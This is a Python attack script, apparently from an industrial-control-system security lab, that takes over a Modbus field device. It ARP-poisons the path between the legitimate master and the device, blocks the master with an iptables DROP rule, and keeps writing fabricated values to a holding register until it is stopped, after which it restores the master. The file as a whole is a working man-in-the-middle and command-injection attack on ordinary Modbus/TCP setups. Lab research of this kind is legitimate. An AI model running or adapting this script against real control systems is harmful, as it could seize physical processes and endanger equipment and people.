"""
Direct Slave Control (B4-3) fabrication attack: fabrication of a master.

Positions attacker between legitimate master and field device, then "locks out" the master.
Sends various write requests to field device, until interrupted by user.
Then, ARP caches are restored and the legitimate master can resume control,
seeing the last value written by the attacker.

Needs root, NET_RAW and NET_ADMIN capabilities from the docker compose file.
"""
import signal
import subprocess
import time
from datetime import datetime

from pymodbus.client import ModbusTcpClient

from mitm_common import ArpSpoofer, get_default_iface

SERVER_IP = "172.28.0.10"   # modbus-server (field device)
MASTER_IP = "172.28.0.11"   # modbus-master (legitimate client, to be locked out)
MODBUS_PORT = 502

TARGET_ADDRESS = 0
CONTROL_VALUES = [1111, 2222, 3333, 4444]  # cycled through to simulate "driving" the process
WRITE_INTERVAL = 5  # seconds. Same as legitimate master

BLOCK_RULE = ["-p", "tcp", "-s", MASTER_IP, "-d", SERVER_IP, "--dport", str(MODBUS_PORT), "-j", "DROP"]


def lock_out_master():
    # drop messages from master
    subprocess.run(["iptables", "-I", "FORWARD", *BLOCK_RULE], check=True)


def restore_master():
    subprocess.run(["iptables", "-D", "FORWARD", *BLOCK_RULE], check=False)


def _raise_keyboard_interrupt(signum, frame):
    raise KeyboardInterrupt


def seize_control():
    client = ModbusTcpClient(SERVER_IP, port=MODBUS_PORT)
    if not client.connect():
        print("Could not connect to field device")
        return

    timestamp = datetime.now().isoformat(timespec="seconds")
    print(f"[{timestamp}] Connected to {SERVER_IP}:{MODBUS_PORT} as the sole active master")

    try:
        i = 0
        while True:
            value = CONTROL_VALUES[i % len(CONTROL_VALUES)]
            rq = client.write_register(TARGET_ADDRESS, value)
            timestamp = datetime.now().isoformat(timespec="seconds")
            if rq.isError():
                print(f"[{timestamp}] Write failed: {rq}")
            else:
                print(f"[{timestamp}] Wrote holding register {TARGET_ADDRESS} = {value} (fabricated master command)")
            i += 1
            time.sleep(WRITE_INTERVAL)
    except KeyboardInterrupt:
        pass
    finally:
        client.close()


def main():
    # restore defaults after interrupt
    signal.signal(signal.SIGTERM, _raise_keyboard_interrupt)

    iface = get_default_iface()
    timestamp = datetime.now().isoformat(timespec="seconds")
    print(f"[{timestamp}] Starting Direct Slave Control: ARP-poisoning (master {MASTER_IP} <-> field device {SERVER_IP})")

    with ArpSpoofer(MASTER_IP, SERVER_IP, iface=iface):
        lock_out_master()
        timestamp = datetime.now().isoformat(timespec="seconds")
        print(f"[{timestamp}] locked out the legitimate master, seizing control of the field device")
        try:
            seize_control()
        finally:
            restore_master()
            timestamp = datetime.now().isoformat(timespec="seconds")
            print(f"[{timestamp}] released the field device back to the legitimate master")


if __name__ == "__main__":
    main()
